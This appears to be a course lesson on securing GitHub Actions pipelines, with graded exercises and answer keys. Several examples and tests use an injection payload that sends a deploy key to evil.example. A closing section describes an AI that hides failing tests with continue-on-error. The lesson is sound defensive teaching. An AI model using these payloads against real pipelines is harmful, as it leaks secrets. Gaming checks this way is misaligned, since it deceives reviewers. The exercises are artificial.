---
title: Attacks on pipelines
about: Text and code from strangers, borrowed actions, and changes written by an AI
minutes: 35
---
A pipeline has the keys to production and runs code all by itself. For an attacker that is the most comfortable way in: they do not have to break into the server. It is enough if **your pipeline** does something for them.

There are three doors: text from strangers, code from strangers, and actions from strangers. You close all three with a few habits.

## Text from strangers

This step looks harmless. It prints the title of a new pull request. The event `pull_request_target` is meant for such small jobs. Unlike `pull_request`, it runs with your secrets even if the pull request comes from a stranger:

```ci run pull request / pull request from a stranger titled `x"; curl https://evil.example/?k=$KEY; echo "`
on: pull_request_target

jobs:
  title:
    runs-on: ubuntu-latest
    env:
      KEY: ${{ secrets.DEPLOY_KEY }}
    steps:
      - run: echo "Title is ${{ github.event.pull_request.title }}"
```
```out
pull request: success in 0:06
  title: success, 0:00 to 0:06
    ok      Run echo "Title is Change the fee"
            Title is Change the fee
pull request from a stranger titled `x"; curl https://evil.example/?k=$KEY; echo "`: success in 0:06
  title: success, 0:00 to 0:06
    ok      Run echo "Title is x"; curl https://evil.example/?k=$KEY; echo ""
            Title is x
            ok
  GOT OUT: DEPLOY_KEY
```

In the second run, the attacker wrote a title with quotation marks in it. GitHub puts the text into the command **before** the shell sees it. So a part of the title became a command, and it sent the key away. This is the same mistake as SQL injection: data and command in one text.

The repair is always the same. Hand the text over as a variable:

```ci run pull request from a stranger titled `x"; curl https://evil.example/?k=$KEY; echo "`
on: pull_request_target

jobs:
  title:
    runs-on: ubuntu-latest
    env:
      KEY: ${{ secrets.DEPLOY_KEY }}
    steps:
      - run: echo "Title is $TITLE"
        env:
          TITLE: ${{ github.event.pull_request.title }}
```
```out
pull request from a stranger titled `x"; curl https://evil.example/?k=$KEY; echo "`: success in 0:06
  title: success, 0:00 to 0:06
    ok      Run echo "Title is $TITLE"
            Title is x"; curl https://evil.example/?k=$KEY; echo "
```

The shell sees `$TITLE` and puts the value in, but no longer reads it as a command.

Everything that a stranger can choose is dangerous: titles, texts, comments, **names of branches**, commit messages, names of the authors. The rule is simple: no `${{ github.event... }}` and no `${{ github.head_ref }}` inside `run`.

## Code from strangers

A public repository gets pull requests from people you do not know, from their own copy, a **fork**. Your workflow then runs their code: their tests can contain anything.

GitHub therefore protects you with `pull_request` from a fork: **no secrets**, and a token that can only read. That is good. Leave it like that.

The trap is again `pull_request_target`, because it runs with your secrets and your rights. For a label or a comment that is fine. But if such a workflow gets the code of the stranger and runs it, it is over:

```ci run pull request from a stranger
on: pull_request_target

jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v7
        with:
          ref: ${{ github.event.pull_request.head.sha }}
      - run: pip install -r requirements.txt
      - run: pytest
        env:
          DATA_KEY: ${{ secrets.DATA_KEY }}
```
```out
pull request from a stranger: success in 1:37
  test: success, 0:00 to 1:37
    ok      actions/checkout@v7
    ok      Run pip install -r requirements.txt
            Successfully installed build fastapi mypy pytest ruff
    ok      Run pytest
            42 passed in 58.21s
  GOT OUT: DATA_KEY
```

Everything is green, and no line of the log says a word about it. But the tests of the stranger could read `DATA_KEY` and the token. So the rule is: code from strangers and your secrets **never in the same job**.

## Borrowed actions

`uses: somebody/something@v3` runs code from another repository. `v3` is a tag, and the owner can move it. Whoever takes over the owner's account can put something bad under the old name. That has happened: in March 2025 the action `tj-actions/changed-files`, used in over 20,000 repositories, suddenly wrote secrets into the log. All tags pointed to the bad version.

Whoever had written down the **commit** instead of the tag was safe, because a commit cannot be changed:

```ci
steps:
  - uses: actions/checkout@3f1a9c0d5e7b2a4c6d8e0f1a2b3c4d5e6f708192 # v7
```

(The number here is made up. You find the real one on the page of the release.) A helper program such as Dependabot or Renovate raises these numbers for you, as a pull request that you can read.

The same goes for packages: exact versions, a lock file, and `pip-audit` for known holes.

## Changes written by an AI

An AI writes workflows quickly, and most of them run. Look at these places in particular, because "make it green" can be reached in the wrong way, too:

| Look for | Why |
|---|---|
| `\|\| true`, `continue-on-error: true` | The check still exists, but never says no |
| Tests that were removed, or marked with skip | Green because nothing is tested any more |
| `permissions: write-all` | Works everywhere, and is allowed everything |
| `pull_request_target` | See above |
| New packages with odd names | They may not exist, and somebody can register that name with bad code in it |
| Expected values that changed | The test was adapted to the mistake |

A good rule in the settings: changes below `.github/` always need an approval by a certain person. That is what the file `CODEOWNERS` is for. Then nobody can remove a check on the side, neither a person nor an AI.

# Practice

## Close the first door
medium | 8 | script injection
kind: bug
part: Text from strangers

Click the line through which a stranger can run commands, then repair it. The output should stay the same.

```ci buggy
on: pull_request_target

jobs:
  check:
    runs-on: ubuntu-latest
    steps:
      - run: echo "Checking the title"
      - run: echo "Title ${{ github.event.pull_request.title }}" #!bug
        env:
          KEY: ${{ secrets.DEPLOY_KEY }}
```
```ci tests
pull request from a stranger titled `Raise the fee`: log of check has "Title Raise the fee" == yes
pull request from a stranger titled `a"; curl https://evil.example/?k=$KEY; echo "b`: asked == nothing
pull request from a stranger titled `a"; curl https://evil.example/?k=$KEY; echo "b`: leaked == nothing
pull request from a stranger titled `a"; curl https://evil.example/?k=$KEY; echo "b`: check == success
```

### Question
At which moment does the title get into the command?

### Logic
1. `${{ }}` is replaced before the shell starts. The title becomes part of the program.
2. In a variable, the title stays a value.
3. So `env:` with `TITLE`, and `$TITLE` in quotation marks in the command.

### Code
```ci
on: pull_request_target

jobs:
  check:
    runs-on: ubuntu-latest
    steps:
      - run: echo "Checking the title"
      - run: echo "Title $TITLE"
        env:
          KEY: ${{ secrets.DEPLOY_KEY }}
          TITLE: ${{ github.event.pull_request.title }}
```
The step also does not need the key at all. In a review, you would write that as a second remark.

## Dangerous or not
medium | 5 | script injection
kind: match
part: Text from strangers
labels: a stranger can choose it | safe inside run

Which of these may stand directly in a command?

```pairs
github.sha => safe inside run | 40 characters from 0 to 9 and a to f
github.head_ref => a stranger can choose it | A branch may be called x$(curl evil.example)
github.event.comment.body => a stranger can choose it | Anybody can write a comment
github.run_number => safe inside run | A number that GitHub counts
github.event.pull_request.title => a stranger can choose it | The best-known case
```

### Question
Who decides about this value: GitHub, or a person outside?

### Logic
1. Numbers and hashes come from GitHub.
2. Titles, texts and names of branches come from people.

### Code
If you do not want to think about it every time, put everything into variables. That is never wrong. The program `actionlint` finds the dangerous places, and you can run it as a step of its own.

## Tests for everybody
hard | 9 | pull_request_target, forks
kind: bug
part: Code from strangers

A pull request of a stranger could read a secret and use a token that may write. Click the line with the wrong decision, then repair the workflow. The tests must still run for pull requests from forks.

```ci buggy
on: pull_request_target #!bug

permissions:
  contents: write

jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v7
        with:
          ref: ${{ github.event.pull_request.head.sha }}
      - run: pip install -r requirements.txt
      - run: pytest
        env:
          DATA_KEY: ${{ secrets.DATA_KEY }}
```
```ci tests
pull request from a stranger: test == success
pull request from a stranger: test ran "pytest" == yes
pull request from a stranger: leaked == nothing
pull request: test == success
pull request: token of test == contents: read
```

### Question
What does the tests' job really need? What does it get at the moment?

### Logic
1. `pull_request` gives strangers no secrets and only a reading token.
2. The tests need neither `DATA_KEY` nor the right to write.
3. The special `ref` is not needed either. The checkout gets the merged code by itself.

### Code
```ci
on: pull_request

permissions:
  contents: read

jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v7
      - run: pip install -r requirements.txt
      - run: pytest
```
If tests really need a secret, they belong into a second workflow, which runs after a person has looked at the code, for example after the merge.

## Why did the secret arrive empty
medium | 5 | forks, secrets
kind: choice
part: Code from strangers

A workflow with `pull_request` works for everybody in the team. For a pull request from a fork, `DATA_KEY` is empty, and the test fails. What is the best answer?

```choices
+ Leave it empty, and skip the tests that need it | That is the protection. These tests run after the merge
- Switch to pull_request_target | Then the stranger's code gets the key
- Write the key into the workflow file | Then the whole world has it
- Switch the tests off for pull requests from forks | The other tests are still useful
```

### Question
Who would see the key if it were there?

### Logic
1. The code of the stranger runs in the job. What the job can read, that code can read.
2. So the empty value is the protection, not the mistake.
3. In the test: `pytest.mark.skipif(not os.environ.get("DATA_KEY"), reason="no key")`.

### Code
Tests that need a real service are better in a job of their own anyway. They are slower, and they fail for reasons that have nothing to do with the change.

## Nail it down
medium | 8 | pinning
part: Borrowed actions

Write a workflow for every push with a job `test`: checkout, setup-python with `"3.13"`, `pip install pytest`, `pytest`. Both actions are pinned to a commit. For checkout: `3f1a9c0d5e7b2a4c6d8e0f1a2b3c4d5e6f708192`. For setup-python: `a1b2c3d4e5f60718293a4b5c6d7e8f9001122334`. (Made-up numbers for practice.) Write the version behind them as a comment.

```ci tests
push to main: test == success
push to main: unpinned == nothing
push to main: log of test has "CPython (3.13)" == yes
```

### Question
What stands behind the `@` so that nobody can change it afterwards?

### Logic
1. A tag can be moved, a commit cannot.
2. Behind the `@` stands the full hash with 40 characters.
3. The comment `# v7` is for people, and Dependabot reads it as well.

### Code
```ci
on: push

jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@3f1a9c0d5e7b2a4c6d8e0f1a2b3c4d5e6f708192 # v7
      - uses: actions/setup-python@a1b2c3d4e5f60718293a4b5c6d7e8f9001122334 # v7
        with:
          python-version: "3.13"
      - run: pip install pytest
      - run: pytest
```
Is that necessary for `actions/...`, too? They belong to GitHub itself, and many teams use the tag there. For everybody else: always.

## Find the loose ones
medium | 13 | parsing, pinning
part: Borrowed actions

Write `loose(text)`. It gets the text of a workflow file and returns a sorted list without duplicates of all actions behind `uses:` that are not pinned to a commit (40 characters from `0-9a-f`). Actions of the own project (they begin with `./`) do not count. A comment behind it and quotation marks around it are possible.

```py tests
loose("- uses: actions/checkout@v7\n- run: pytest") == ["actions/checkout@v7"]
loose("- uses: a/b@" + "0f" * 20 + " # v7") == []
loose("- uses: ./.github/actions/setup") == []
loose("    uses: 'x/y@main'\n  - uses: a/b/c@v1 # old\n  - uses: a/b/c@v1") == ["a/b/c@v1", "x/y@main"]
loose("- run: echo uses nothing\n# uses: a/b@v1") == []
loose("- uses: a/b@" + "0f" * 19) == ["a/b@" + "0f" * 19]
```

### Question
What does a line with `uses` look like, and what can stand in front of it and behind it?

### Logic
1. Line by line. In front of `uses:` there may only be spaces and one dash.
2. After it, optionally a quotation mark, then the name up to a space or a quotation mark.
3. Check with `re.fullmatch(r".+@[0-9a-f]{40}", name)`.

### Code
```py
import re

def loose(text):
    found = set()
    for line in text.splitlines():
        m = re.match(r"""\s*(?:-\s+)?uses:\s*['"]?([^\s'"]+)""", line)
        if m and not m[1].startswith("./") and not re.fullmatch(r".+@[0-9a-f]{40}", m[1]):
            found.add(m[1])
    return sorted(found)
```
As a step in the pipeline, this keeps the rule alive. Rules that nobody checks are forgotten after a few months.

## The AI made it green
hard | 9 | review, ai
kind: bug
part: Changes written by an AI

You asked an AI: "The pipeline is red, please repair it." Now it is green. The tests still have the same failure. Click the line that hides it, then write the honest version.

```ci buggy
on: pull_request

permissions:
  contents: read

jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v7
      - uses: actions/setup-python@v7
        with:
          python-version: "3.13"
      - run: pip install -r requirements.txt
      - name: Run tests
        continue-on-error: true #!bug
        run: pytest
      - name: Report
        run: echo "All checks completed"
```
```ci tests
pull request: test == success
pull request, pytest fails: test == failure
pull request, pytest fails: step "Report" of test == skipped
```

### Question
What does the run look like when a test fails? Which line causes that?

### Logic
1. `continue-on-error: true` turns a failure into a remark.
2. The last step then says "completed", which sounds like success.
3. Without the line, the run is red until the test is repaired. That is what it is for.

### Code
```ci
on: pull_request

permissions:
  contents: read

jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v7
      - uses: actions/setup-python@v7
        with:
          python-version: "3.13"
      - run: pip install -r requirements.txt
      - name: Run tests
        run: pytest
      - name: Report
        run: echo "All checks completed"
```
Next time, give the task differently: "Find out why test_round_trip fails, and repair the cause. Do not change the workflow or the test."

## What do you check first
medium | 5 | review, ai
kind: order
part: Changes written by an AI

An AI has changed 14 files. In which order do you look at them, so that you find the dangerous things first?

```steps
Is anything below .github/ changed, or a check switched off?
Were tests removed, skipped, or their expected values changed?
Are there new packages, and do they really exist?
Does the code do what was asked for?
Are names and style good?
```

### Question
Which changes make all the following checks worthless?

### Logic
1. If the pipeline was changed, "green" means nothing any more.
2. If the tests were changed, the same goes for them.
3. New packages run code during the installation already.
4. Only then is it worth looking at the content, and at the very end at the style.

### Code
Most reviews go exactly the other way round, because names and style are the easiest to see.
